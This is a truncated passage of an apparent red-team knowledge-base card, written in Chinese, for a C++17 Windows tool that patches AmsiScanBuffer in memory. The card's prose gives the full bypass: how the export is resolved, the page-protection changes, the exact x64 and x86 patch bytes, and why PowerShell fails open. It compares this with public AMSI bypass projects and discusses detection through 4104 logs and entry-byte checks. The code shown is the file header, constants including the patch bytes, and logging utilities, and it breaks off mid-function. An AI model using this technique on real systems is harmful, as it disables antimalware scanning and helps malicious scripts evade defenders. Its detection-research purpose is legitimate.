# AMSI AmsiScanBuffer 内存补丁（R-C2X-29）
语言/运行时：C++17（MSVC x64；仅当前进程） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、MSVC 19.3x（VS 2022 x64 工具集） ｜ 前提与权限：仅自有隔离靶场进程或自建测试虚拟机；在自身进程地址空间运行，无需跨进程权限；`amsi.dll` 位于 System32、`.text` 页可临时改保护；PowerShell 5.1 适用性见正文 ｜ 动作：LoadLibraryW("amsi.dll") → GetProcAddress("AmsiScanBuffer") → VirtualProtect(PAGE_EXECUTE_READWRITE) → 写入返回 E_INVALIDARG=0x80070057 的 6 字节桩 → FlushInstructionCache → VirtualProtect 恢复原权限；可选 `--restore` 与异常回滚 ｜ 占位符：`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-29 的完整可编译 C++17 单文件实现，源文件保存为 `AmsiScanBuffer补丁.cpp`（UTF-8 无 BOM）。程序只在**自己的当前进程**内定位 `amsi.dll` 的 `AmsiScanBuffer` 导出，保存入口原 6 字节，把 `.text` 页临时改为 `PAGE_EXECUTE_READWRITE`，写入 `B8 57 00 07 80 C3`（`mov eax,0x80070057; ret`），刷新指令缓存并恢复原页保护，随后可选执行无害探针验证返回值。用途是验证 AMSI 遥测依赖与检测规则：确认「扫描入口返回失败」时 PowerShell 状态事件、4104 脚本块日志、AMSI operational 日志与 EDR 内存扫描各自如何变化，以及基于导出表入口字节和页保护变化的规则能否命中。

只在已授权隔离靶场、自有测试虚拟机或自建测试进程内演示；不提供绕过第三方安全产品的部署步骤，不跨进程改写，不修改磁盘 `amsi.dll`，不注入 `powershell.exe` 或其他既有进程，不写真实地址、凭据、密钥或恶意载荷，不提交二进制。补丁仅对当前进程有效，进程退出或重启后消失；要观察 PowerShell 的 AMSI 行为需另行在自有靶场按检测规则验证，本卡不提供把补丁送进其他进程的手段。

**PowerShell 5.1 适用性**：Windows 10/11 内置的 Windows PowerShell 5.1 自 5.1 起把脚本块交给 AMSI（库内 [security-features.md](../../../../内存与执行环境/无文件执行与脚本引擎/上游原文/MicrosoftDocs-PowerShell-Docs/reference/docs-conceptual/security/security-features.md) 第 50–58 行）。本卡 C++ 程序作为独立进程运行时不改变另一个 `powershell.exe` 的 `amsi.dll`；5.1 与 7.x 的差异（7.3 起送检数据扩展为包含 .NET 方法调用；库内归档的 PowerShell 源码为 7.x）及 5.1 的 ConstrainedLanguage、4104 细节须在目标环境按版本 manifest 核对，本卡未实测 5.1。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：`<CONFIG_FILE>`、`<LOG_LEVEL>` 按 `命令行参数 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏` 合并，日志写到 `stderr`，退出码 0–4，错误短码取 D02 第 5.2 节。卡头、代码单元与收尾四节按 [数据契约](../../../../../../项目文档/数据契约.md)「代码卡」一节，写法与注释按 [写作规范](../../../../../../项目文档/写作规范.md)。

### 调用链关键约定与易错点

1. **函数签名与 `E_INVALIDARG=0x80070057` 的返回语义**。`amsi.h` 中 `HRESULT AmsiScanBuffer(HAMSICONTEXT amsiContext, PVOID buffer, ULONG length, LPCWSTR contentName, HAMSISESSION amsiSession, AMSI_RESULT *result)`；`length` 是字节数，`amsiSession` 可为 `nullptr`，成功返回 `S_OK`，否则返回 HRESULT 错误码，调用方应用 `AmsiResultIsMalware` 判断 `*result`（见库内 [nf-amsi-amsiscanbuffer.md](../../../../终端检测机制深挖/AMSI架构与绕过/上游原文/sdk-api/sdk-api-src/content/amsi/nf-amsi-amsiscanbuffer.md) 第 57–85 行）。`0x80070057` 是 `HRESULT_FROM_WIN32(ERROR_INVALID_PARAMETER)`，即 `E_INVALIDARG`。补丁桩只设置 `EAX` 并 `ret`，**不读参数、不写 `*result`**，因此绝不能返回 `S_OK`（否则调用方会读到未初始化的 `result`）。补丁生效依赖调用方对失败的处理：PowerShell 7.x 在 `!Utils.Succeeded(hr)` 时不读 `result`，直接返回 `AMSI_RESULT_NOT_DETECTED` 并写状态事件 `AmsiScanBuffer-0x80070057`（十进制 `-2147024809`，见 [SecuritySupport.cs](../../../../终端检测机制深挖/AMSI架构与绕过/上游原文/PowerShell/src/System.Management.Automation/security/SecuritySupport.cs) 第 1468–1473 行）；若调用方采用失败关闭（fail-closed），该补丁反而导致拒绝执行。这是调用方设计选择，不是 AMSI 协议要求。

2. **x64 补丁字节 `B8 57 00 07 80 C3` 的含义与适用前提**。`B8` = `mov eax, imm32`，`57 00 07 80` 按小端为 `0x80070057`；`C3` = `ret`，x64 调用约定下返回值在 `EAX`、栈清理由调用方负责，故用 `ret` 而非 `ret 0x18`。x86 对照为 8 字节 `B8 57 00 07 80 C2 18 00`（`ret 0x18`，stdcall 由被调方清 6 个参数 ×4 字节 = 24 = `0x18`）；选错位数会破坏栈或造成参数不平衡，本卡仅允许 x64 构建。适用前提：补丁落在 `AmsiScanBuffer` 入口（PowerShell 走该导出，不是 `AmsiScanString`）；调用方失败放行；目标页可临时改为可写；仅影响当前进程。CFG/CIG/ACG 或第三方安全产品保护 `amsi.dll` 页时 `VirtualProtect` 可能失败，本库未实测具体返回码。

3. **页保护变更、原字节保存/恢复与 `FlushInstructionCache`**。`amsi.dll` 的 `.text` 页通常是 `PAGE_EXECUTE_READ`（`0x20`），`VirtualProtect(addr, 6, PAGE_EXECUTE_READWRITE /* 0x40 */, &old)` 按 4 KiB 页粒度改保护，可能覆盖同页相邻函数。程序先用 `VirtualQuery` 核对 `Type=MEM_IMAGE` 与 `RegionSize >= 6`、用 `GetModuleFileNameW` 核对加载路径位于 System32，再保存原 6 字节并写备份文件；写入采用 `volatile` 逐字节循环加内存屏障，随后 `FlushInstructionCache(GetCurrentProcess(), addr, 6)` 清除指令缓存以覆盖其他执行核与并行调用，再用 `VirtualQuery` 得到的基线保护值恢复页保护并回读校验。任何一步失败都回滚到保存的原字节并恢复基线保护。两次 `VirtualProtect` 之间的 RWX 窗口极短，轮询页保护不可靠，应结合入口字节与磁盘映像对比。`LoadLibraryW(L"amsi.dll")` 不带绝对路径存在 DLL 搜索顺序风险，本卡校验实际加载路径必须为 System32 下的 `amsi.dll`，不匹配即拒绝并退出 3；PowerShell 7.x 的 `[DefaultDllImportSearchPaths(System32)]` 是同类加固，其他宿主是否同样加固不在本卡范围。

4. **PowerShell 5.1 与 7.x 差异、ConstrainedLanguage 与脚本块日志 4104**。Windows PowerShell 5.1 在 Windows 10 及以上把脚本块交给 AMSI；PowerShell 7.3 起扩大送检数据，包含 .NET 方法调用。ConstrainedLanguage 由应用控制策略（AppLocker / App Control for Business 的 System Lockdown）决定，限制会话可用的 cmdlet 与 .NET 类型，与 AMSI 是两条独立控制面：补丁不改变语言模式，也不解除 CLM。4104 位于 `Microsoft-Windows-PowerShell/Operational`，由 PowerShell 引擎在脚本块创建/编译时写（`CompiledScriptBlock.cs:1421` 的 `LogScriptBlockCreation`，开 `ScriptBlockLogging` 时生效），与 `AmsiScanBuffer` 的返回值无关；**补丁不阻止 4104 事件，也不阻止 PowerShell 自身或 ETW 会话的事件**（包括 PowerShell Analytic 通道的 AMSI 状态事件与内核 ETW-TI）。因此可用 4104 与 AMSI 状态/Defender 检出做时间对照，识别「扫描降级但脚本文本已被记录并执行」的窗口；Analytic 通道默认不落盘，需显式开启。

5. **与库内 `AmsiScanBufferBypass` 及 C# 版本的对照**。库内已原文保存两份 C# 实现，本卡不重复复制源码，只相对链接引用并列出事实差异：

| 对比项 | [AmsiBypass.cs](../../../../终端检测机制深挖/AMSI架构与绕过/上游原文/AmsiScanBufferBypass/AmsiBypass.cs)（`rasta-mouse/AmsiScanBufferBypass`，commit `90ac15b72430a9d3920a1e535aa216da7c8f147c`，GPL-3.0-only） | [Amsi.cs](../../../../终端检测机制深挖/AMSI架构与绕过/上游原文/SharpSploit/Amsi.cs)（`cobbr/SharpSploit`，commit `c16931ddb8cd2335e0bd26feb9aaa35f449d48db`，BSD-3-Clause） | 本卡 C++17（项目原创，MIT） |
| --- | --- | --- | --- |
| 导出解析与改保护 | `LoadLibrary("amsi.dll")` → `GetProcAddress("AmsiScanBuffer")` → `VirtualProtect(0x40)` → `Marshal.Copy` → `VirtualProtect(oldProtect)` | 同左，包在 `try/catch` 中，返回 `bool` | 同左，但校验加载路径在 System32、`VirtualQuery` 为 `MEM_IMAGE`、磁盘 PE 导出入口字节 |
| 补丁字节 | x64 6 字节 `B8 57 00 07 80 C3`；x86 8 字节 `B8 57 00 07 80 C2 18 00` | 字节数组相同 | 仅 x64 6 字节，编译期校验 x64 |
| 原字节与恢复 | 不保存原字节，无恢复路径 | 不保存原字节，异常只打印消息并返回 `false` | 保存原字节 + 写备份文件 + `--restore` + 校验失败/异常回滚 |
| `FlushInstructionCache` | 未调用 | 未调用 | 写入后调用，并回读校验字节 |
| 配置、日志与错误 | 无 | 无 | D02 四层配置、`stderr` JSON Lines、退出码 0–4 |

逐行注释见库内 [AmsiScanBuffer补丁实现对照注释.md](../../../../终端检测机制深挖/AMSI架构与绕过/拆解注释/AmsiScanBuffer补丁实现对照注释.md)，机制与成立条件见 [机制与源码拆解.md](../../../../终端检测机制深挖/AMSI架构与绕过/机制与源码拆解.md) 第 6、10 节。GPL/BSD 原文仅作链接引用，本卡源码不与其合并再分发。

## 配置、占位符与日志

占位符按 D02 第 2 节，只列本卡用到的项：

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；入口路径 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB，UTF-8 无 BOM，顶层须为对象 |
| `<LOG_LEVEL>` | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | 日志过滤级别，低于该级别的日志不写 |

本卡自有程序选项（不是 D02 占位符）：`--selftest`（只解析占位符与配置、输出将要修改的字节与长度，不调用 `LoadLibraryW`/`VirtualProtect`，不修改任何内存）、`--restore`（把 `AmsiScanBuffer` 入口恢复为原字节，优先读 `--backup` 文件，缺失时从磁盘 System32 的 `amsi.dll` 导出表重算）、`--backup <file>`（备份/恢复用的十六进制文本路径，≤260 字符，默认 `./amsi_scanbuffer_backup.txt`）、`--probe`（补丁后用无害测试串调用 `AmsiScanBuffer`，核对返回 `0x80070057` 且 `*result` 未变；先调用 `AmsiInitialize` 建立合法上下文，失败则跳过探针并记 WARN）、`--help`（打印用法退出 0）。

合并顺序：命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译期默认宏。默认配置文件不存在时跳过文件层；显式 `--config` 或 `CSKF_CONFIG` 指向的文件不存在/不可读退出 1；JSON 语法、BOM、非 UTF-8、重复键、顶层非对象退出 3（`E_JSON`）；字段类型不符退出 3（`E_VERIFY`）；`<LOG_LEVEL>` 非枚举或 `--backup` 路径非法退出 1；未知字段忽略并只记一次计数告警，不打印字段名与值。

隔离靶场 `cskf.json` 示例（仅本卡字段）：

```json
{
  "log_level": "INFO"
}
```
条件：仅在隔离靶场的临时目录使用；该文件不含真实令牌、凭据与主机信息，测试后删除，不提交入库。
检测/噪声：读取配置文件本身不产生目标侧改动；`config.loaded` 只记日志级别与模式标记，不打印配置内容与备份字节。

日志字段按 D02 第 4 节：`ts`（RFC 3339 UTC 毫秒，带 `Z`）、`level`、`component`（固定 `amsipatch`）、`event`、`session_id`（固定空串）、`task_id`（固定空串）、`rc`（0–4）、`msg`（单行 ≤256 字节），可选 `err`、`bytes`（写入/读取的字节数）、`duration_ms`。事件名：`config.load`、`config.loaded`、`config.unknown`、`fatal`、`selftest.begin`、`selftest.ok`、`module.loaded`、`module.reject`、`export.resolved`、`query.ok`、`disk.orig`、`backup.written`、`backup.read`、`patch.protect`、`patch.applied`、`patch.already_patched`、`patch.memory_diff`、`patch.rollback`、`probe.init`、`probe.check`、`restore.applied`、`restore.not_needed`、`restore.unknown_bytes`。

一条虚构的成功流程日志示例（地址、时间与 RVA 均为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"amsipatch","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: log_level=INFO selftest=0 restore=0 probe=1"}
{"ts":"2026-12-22T08:00:00.125Z","level":"INFO","component":"amsipatch","event":"module.loaded","session_id":"","task_id":"","rc":0,"msg":"amsi.dll loaded from System32: 0x7FFB12340000"}
{"ts":"2026-12-22T08:00:00.126Z","level":"INFO","component":"amsipatch","event":"export.resolved","session_id":"","task_id":"","rc":0,"msg":"AmsiScanBuffer resolved: 0x7FFB1234A2B0 rva=0x62B0"}
{"ts":"2026-12-22T08:00:00.127Z","level":"INFO","component":"amsipatch","event":"query.ok","session_id":"","task_id":"","rc":0,"msg":"baseline: Type=MEM_IMAGE Protect=PAGE_EXECUTE_READ (0x20) RegionSize=0x6000"}
{"ts":"2026-12-22T08:00:00.128Z","level":"INFO","component":"amsipatch","event":"backup.written","session_id":"","task_id":"","rc":0,"msg":"original bytes saved: B8 ... (6 bytes)","bytes":6}
{"ts":"2026-12-22T08:00:00.130Z","level":"INFO","component":"amsipatch","event":"patch.applied","session_id":"","task_id":"","rc":0,"msg":"function entry bytes written and verified; protection restored to 0x20","bytes":6}
{"ts":"2026-12-22T08:00:00.131Z","level":"INFO","component":"amsipatch","event":"probe.check","session_id":"","task_id":"","rc":0,"msg":"probe returned 0x80070057 and result unchanged"}
```
条件：仅在已授权隔离靶场运行；`stderr` 日志由调用方按需重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验。
检测/噪声：日志是本程序自产记录，不是系统遥测；`msg` 含模块地址、RVA、基线与写入字节数，属于本机操作留痕，不含凭据与测试内容。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 成功；补丁写入、回读与保护恢复均成功；`--restore` 成功或无需恢复；入口已是补丁字节时的幂等退出 |
| 1 | `E_ARG` | 未知参数或缺值、`--log-level` 非枚举、`--backup` 路径为空/非法 UTF-8/超过 260 字符、显式 `--config` 不存在或不可读、`<LOG_LEVEL>` 枚举非法 |
| 2 | `E_INTERNAL` | `LoadLibraryW`/`GetProcAddress`/`VirtualQuery`/`VirtualProtect`/`FlushInstructionCache` 非权限错误；备份文件写入失败（非拒绝访问）；回滚失败；未预期异常 |
| 3 | `E_JSON` / `E_VERIFY` | JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB、尾随内容（`E_JSON`）；JSON 字段类型不符、非 x64 构建、加载的 `amsi.dll` 不在 System32、`VirtualQuery` 非 `MEM_IMAGE` 或区域不足 6 字节、备份文件格式非法、写入回读不符、磁盘导出表解析失败、探针返回值或 `*result` 不符（`E_VERIFY`） |
| 4 | `E_PERM` | `VirtualProtect` 或备份文件写入返回 `ERROR_ACCESS_DENIED`；默认配置文件读取被拒 |

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS AmsiScanBuffer补丁.cpp kernel32.lib`（MSVC 19.3x 及以上，VS 2022 x64 工具；Windows SDK 10.0.22621；输出 `AmsiScanBuffer补丁.exe`，编译产物不提交；MinGW-w64 语法检查：`g++ -std=c++17 -Wall -Wextra -fsyntax-only AmsiScanBuffer补丁.cpp`）。

## 代码单元

源码按职责分为 11 段，下方每段依次给出解析、代码块与条件/检测说明；各段按源码顺序拼合（去掉各块首行段标注注释）即得 `AmsiScanBuffer补丁.cpp`。

### 1. 文件头、编译期默认值与全局常量

本段给出 `AmsiScanBuffer补丁.cpp` 的编译前提、头文件、两个编译期占位符默认宏，以及随后各段共用的常量、上限与受控异常类型 `PatchError`。它不调用任何系统 API，只提供编译期配置与全局约束；两个宏仅在命令行、`CSKF_*` 环境变量与 JSON 均未提供时兜底，正式运行由 `resolve_options` 判定最终 `<LOG_LEVEL>`。

```cpp
// AmsiScanBuffer补丁.cpp 第 1/11 段：文件头、编译期默认值与全局常量
// AmsiScanBuffer补丁.cpp 第 1/11 段：文件头、编译期默认值与全局常量
// AmsiScanBuffer补丁.cpp — R-C2X-29：AMSI AmsiScanBuffer 内存补丁（C++17，MSVC x64，仅当前进程）
// 调用链：LoadLibraryW("amsi.dll") -> GetProcAddress("AmsiScanBuffer") -> VirtualQuery 基线
//   -> 保存原 6 字节并写备份 -> VirtualProtect(PAGE_EXECUTE_READWRITE)
//   -> 写 B8 57 00 07 80 C3 -> FlushInstructionCache -> VirtualProtect(恢复基线保护) -> 回读校验
// 选项：--selftest（只解析配置并输出将要修改的字节与长度，不碰内存）、
//       --restore（用 --backup 或磁盘 System32 的 amsi.dll 导出字节恢复原字节）、
//       --probe（用无害串核对补丁返回 0x80070057 且不写 *result）、--help
// 配置（R-C2X-D02）：命令行 > CSKF_* 环境变量 > JSON 字段 > 编译期默认宏；stderr JSON Lines；退出码 0–4。
// 安全边界：仅限已授权隔离靶场/自有测试虚拟机/自建测试进程；不跨进程、不改磁盘 amsi.dll、
//           不提供绕过第三方安全产品的部署步骤。
// 目标系统版本宏：0x0A00 对应 Windows 10/11，确保 GetSystemTimePreciseAsFileTime 等 API 声明可见。
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00
#endif
// 精简 Win32 头文件以缩短编译时间，并禁止 min/max 宏与标准库 std::min/std::max 冲突。
#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#ifndef NOMINMAX
#define NOMINMAX
#endif
// windows.h 提供 Win32 内存/模块/文件 API；标准库依次提供最小/拷贝、定长数组、
// 原子屏障、定宽整数、格式化输出、环境变量、异常、字段映射、集合、字符串与字节缓冲。
#include <windows.h>
#include <algorithm>
#include <array>
#include <atomic>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <exception>
#include <map>
#include <set>
#include <string>
#include <vector>
// D02 占位符编译期默认宏：仅作兜底占位符，可在 cl 命令行用 /DCSKF_*_DEFAULT=... 覆盖。
// 最终生效值由 resolve_options 按「命令行 > 环境变量 > JSON > 编译宏」合并得到。
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"   // D02 <LOG_LEVEL> 默认值
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"  // D02 <CONFIG_FILE> 默认入口
#endif
// 匿名命名空间：内部链接，避免污染全局符号；所有实现仅本翻译单元可见。
namespace {
// 以下常量集中定义日志组件名、目标导出、默认备份路径与 x64 补丁字节。
// kPatchLen=6 与 kPatchBytes 只在 x64 成立；x86 需 8 字节 ret 0x18 桩，故 run 有位数校验。
constexpr const char* kComponent = "amsipatch";    // D02 日志 component
constexpr const char* kExportName = "AmsiScanBuffer";
constexpr const wchar_t* kAmsiModule = L"amsi.dll";
constexpr const char* kDefaultBackup = "./amsi_scanbuffer_backup.txt";
constexpr size_t kPatchLen = 6;  // x64 补丁长 6 字节；x86 为 8 字节 ret 0x18，本卡不支持
// B8 = mov eax,imm32；57 00 07 80 = 小端 0x80070057 = E_INVALIDARG；
// C3 = ret（x64 栈清理由调用方负责，不能写 ret 0x18）
constexpr uint8_t kPatchBytes[kPatchLen] = {0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3};
// 补丁桩的返回码，供 --probe 核对，也用于 --selftest 的 stdout 输出。
constexpr uint32_t kEInvalidArg = 0x80070057u;
// 输入规模上限：配置文件 1 MiB（D02）、磁盘 amsi.dll 64 MiB、备份文本 8 KiB、
// 路径 260 字符（D02 path）、单行 msg 256 字节（D02 msg）、JSON 嵌套 16 层。
constexpr size_t kMaxConfigBytes = 1024u * 1024u;  // D02 <CONFIG_FILE> 上限
constexpr size_t kMaxDllBytes = 64u * 1024u * 1024u;
constexpr size_t kMaxBackupBytes = 8192;
constexpr size_t kMaxPathChars = 260;              // D02 path 上限
constexpr size_t kMaxMsgBytes = 256;               // D02 msg 上限
constexpr int kMaxJsonDepth = 16;
// 全局日志过滤阈值：0=DEBUG、1=INFO、2=WARN、3=ERROR；配置合并完成前按 INFO 过滤。
int g_log_level = 1;  // 0=DEBUG 1=INFO 2=WARN 3=ERROR；配置合并前按 INFO 过滤
// 受控异常：内存已改动时由 main 的 catch 用原字节回滚。
// 携带退出码 rc、日志 err 短码详情与可读 msg；what() 返回 msg 的 c_str 供 catch 记录。
struct PatchError : std::exception {
    int rc; std::string err; std::string msg;
    // 构造时保存退出码、err 字段文本与异常消息；不抛异常，供补丁/探针失败分支抛出。
    PatchError(int r, const std::string& e, const std::string& m) : rc(r), err(e), msg(m) {}
    // std::exception 接口：返回已保存的消息指针，字符串生命周期由本对象保证。
    const char* what() const noexcept override { return msg.c_str(); }
};
```
条件：见卡头前提；本段另需按 C++17 与 Windows SDK 10.0.22621 以 MSVC x64 编译，可在 `cl` 命令行用 `/DCSKF_*_DEFAULT=...` 覆盖两个默认宏，默认值只作隔离靶场占位符。
检测/噪声：无独立行为，随主流程（配置合并、补丁与恢复流程 run）触发；本段只有编译期声明与宏，运行时不产生文件、模块或内存事件。

### 2. 时间、十六进制与错误码格式化

本段提供日志时间戳、地址/字节/错误码格式化与十六进制文本解析工具，供配置校验、备份文件格式与 D02 JSON Lines 日志复用。`utc_now_ms` 输出固定 UTC 毫秒时间；`parse_hex_bytes` 严格校验备份文件中 `orig_hex=` 后的定长十六进制字节串，格式不符返回 `false` 由调用方归 `BackupResult::BadFormat`。

```cpp
// AmsiScanBuffer补丁.cpp 第 2/11 段：时间、十六进制与错误码格式化
// AmsiScanBuffer补丁.cpp 第 2/11 段：时间、十六进制与错误码格式化
// ---------------- 时间、十六进制、错误码与 D02 JSON Lines 日志 ----------------
// utc_now_ms：生成 D02 要求的 RFC 3339 UTC 毫秒时间戳（YYYY-MM-DDTHH:MM:SS.mmmZ）。
// 输入为系统时钟，返回带 Z 后缀的字符串；使用 100ns 精度 FILETIME 再转 UTC SYSTEMTIME，无失败分支。
std::string utc_now_ms() {
    FILETIME ft; GetSystemTimePreciseAsFileTime(&ft);  // UTC 100ns 精度
    SYSTEMTIME st; FileTimeToSystemTime(&ft, &st);     // 输出 UTC
    char buf[40];
    // 毫秒占 3 位补零；40 字节缓冲可容纳「年-月-日T时:分:秒.毫秒Z」与 NUL。
    std::snprintf(buf, sizeof(buf), "%04u-%02u-%02uT%02u:%02u:%02u.%03uZ",
                  st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond, st.wMilliseconds);
    return buf;
}
// hex_dw：把 32 位无符号整数格式化为大写 0x 十六进制，用于保护常量、RVA 与页数展示。
std::string hex_dw(unsigned long v) {
    char buf[32]; std::snprintf(buf, sizeof(buf), "0x%lX", v); return buf;
}
// hex_ptr：把指针地址按 uintptr_t 转成 64 位大写十六进制，避免 32/64 位格式化宽度不一致。
std::string hex_ptr(const void* p) {
    char buf[32];
    std::snprintf(buf, sizeof(buf), "0x%llX", static_cast<unsigned long long>(reinterpret_cast<uintptr_t>(p)));
    return buf;
}
// hex_bytes：把 n 字节数组编码为空格分隔的大写十六进制文本，用于备份文件与日志中的 orig_hex/patch_hex。
// 输入字节指针与长度，调用方保证 p 至少 n 字节有效；返回格式化字符串，无失败分支。
std::string hex_bytes(const uint8_t* p, size_t n) {
    static const char* h = "0123456789ABCDEF";  // 高/低半字节查表，避免 snprintf 逐字节开销
    std::string s;
    for (size_t i = 0; i < n; ++i) { if (i) s += ' '; s += h[p[i] >> 4]; s += h[p[i] & 0x0Fu]; }
    return s;
}
// hex_val：把单个十六进制字符转成 0..15；输入非 0-9/a-f/A-F 时返回 -1 供调用方判非法格式。
int hex_val(char c) {
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
}
// parse_hex_bytes：解析空格/制表符分隔的十六进制文本到 n 字节输出缓冲。
// 输入 s 与 out、长度 n；返回 true 表示恰好 n 字节且全部字符合法；长度不符或含非十六进制字符返回 false。
bool parse_hex_bytes(const std::string& s, uint8_t* out, size_t n) {
    std::string t;
    for (char c : s) if (c != ' ' && c != '\t') t.push_back(c);  // 允许空格分隔
    if (t.size() != n * 2) return false;  // 长度必须恰好为 6 字节
    for (size_t i = 0; i < n; ++i) {
        int hi = hex_val(t[2 * i]), lo = hex_val(t[2 * i + 1]);  // 每两个字符拼一个字节
        if (hi < 0 || lo < 0) return false;  // 任一半字节非法即判格式错误
        out[i] = static_cast<uint8_t>((hi << 4) | lo);
    }
    return true;
}
// win32_desc：把 Win32 错误码映射为可读名称加十进制数值，仅用于日志可读性；未知错误码输出 win32=<n>。
std::string win32_desc(DWORD e) {  // 仅用于日志可读性；未知错误码输出 win32=<n>
    static const struct { DWORD code; const char* name; } kNames[] = {
        {ERROR_SUCCESS, "ERROR_SUCCESS"}, {ERROR_FILE_NOT_FOUND, "ERROR_FILE_NOT_FOUND"},
        {ERROR_PATH_NOT_FOUND, "ERROR_PATH_NOT_FOUND"}, {ERROR_ACCESS_DENIED, "ERROR_ACCESS_DENIED"},
        {ERROR_INVALID_PARAMETER, "ERROR_INVALID_PARAMETER"}, {ERROR_NOACCESS, "ERROR_NOACCESS"},
        {ERROR_NOT_ENOUGH_MEMORY, "ERROR_NOT_ENOUGH_MEMORY"}
    };
    for (const auto& x : kNames) if (x.code == e) return std::string(x.name) + " (" + std::to_string(e) + ")";
    return "win32=" + std::to_string(e);
}
// err_code：拼接 D02 日志 err 字段的「短码: 详情」文本；不校验短码，由调用方保证合法。
std::string err_code(const char* c, const std::string& r) { return std::string(c) + ": " + r; }
// err_win：在 err_code 基础上追加 win32_desc 的错误码描述，供权限/IO 失败日志使用。
std::string err_win(const char* c, const std::string& r, DWORD e) { return err_code(c, r + " (" + win32_desc(e) + ")"); }
```
条件：见卡头前提；本段为纯内存计算，无额外系统前提。
检测/噪声：无独立行为，随主流程（配置合并、备份与补丁流程 run）触发；不产生文件、模块或网络事件。

### 3. UTF-8 校验、JSON 转义与 D02 日志

本段实现 UTF-8 合法性校验与转义、单行截断、级别判定以及 `emit_log`：按 `g_log_level` 过滤后向 `stderr` 输出单行 JSON Lines，固定字段为 `ts`/`level`/`component`/`event`/`session_id`/`task_id`/`rc`/`msg`，可选 `err` 与 `bytes`，单条上限 4 KiB。`is_valid_utf8` 拒绝过长编码、代理项与超范围码点，既用于 JSON 文本校验也决定 `json_escape` 对非法高字节的 `\u00XX` 转义策略。

```cpp
// AmsiScanBuffer补丁.cpp 第 3/11 段：UTF-8 校验、JSON 转义与 D02 日志
// AmsiScanBuffer补丁.cpp 第 3/11 段：UTF-8 校验、JSON 转义与 D02 日志
// is_valid_utf8：完整校验字节串是否为合法 UTF-8；返回 true 表示全部序列合法。
// 拒绝截断序列、孤立续字节、过长编码、UTF-16 代理项（D800..DFFF）与超过 U+10FFFF 的码点。
bool is_valid_utf8(const std::string& s) {  // 拒绝 BOM 之外的非法序列、代理项与超长编码
    size_t i = 0;
    while (i < s.size()) {
        const unsigned char c = static_cast<unsigned char>(s[i]);  // 按无符号字节读取首字节
        if (c < 0x80) { ++i; continue; }  // ASCII 单字节直接通过
        // 按首字节前缀判断后续续字节数：110xxxxx=1、1110xxxx=2、11110xxx=3，其余非法。
        int cont = (c & 0xE0) == 0xC0 ? 1 : ((c & 0xF0) == 0xE0 ? 2 : ((c & 0xF8) == 0xF0 ? 3 : -1));
        if (cont < 0 || i + static_cast<size_t>(cont) >= s.size()) return false;  // 非法前缀或序列被截断
        uint32_t cp = c & (cont == 1 ? 0x1Fu : cont == 2 ? 0x0Fu : 0x07u);  // 取首字节承载的码点位
        if ((cont == 1 && cp < 2) || (cont == 3 && cp > 4)) return false;  // 拒绝过长编码（overlong）
        for (int k = 1; k <= cont; ++k) {  // 逐个续字节校验并拼入码点
            const unsigned char cc = static_cast<unsigned char>(s[i + k]);
            if ((cc & 0xC0) != 0x80) return false;  // 续字节必须形如 10xxxxxx
            cp = (cp << 6) | (cc & 0x3Fu);  // 低 6 位并入码点
        }
        // 3 字节序列不得小于 0x800 或落入代理区；4 字节序列不得小于 0x10000 或大于 0x10FFFF。
        if ((cont == 2 && (cp < 0x800u || (cp >= 0xD800u && cp <= 0xDFFFu))) ||
            (cont == 3 && (cp < 0x10000u || cp > 0x10FFFFu))) return false;
        i += static_cast<size_t>(cont) + 1;  // 前移一个完整码点
    }
    return true;
}
// json_escape：把任意文本转义为 JSON 字符串内容（不含外层引号）；输入 s，返回转义后字符串。
// 先做 UTF-8 校验：合法时仅转义控制字符与引号/反斜杠，非法时把 >=0x80 的字节也转成 \u00XX 保证输出合法 ASCII。
std::string json_escape(const std::string& s) {
    const bool ok = is_valid_utf8(s);  // 先判定原文是否合法，决定 >=0x80 字节的处理方式
    std::string out;
    for (unsigned char c : s) {  // 按无符号字节遍历，避免高位字节被当作负字符
        // 先处理 JSON 必须转义的引号、反斜杠与常见控制字符
        if (c == '"') out += "\\\"";
        else if (c == '\\') out += "\\\\";
        else if (c == '\n') out += "\\n";
        else if (c == '\r') out += "\\r";
        else if (c == '\t') out += "\\t";
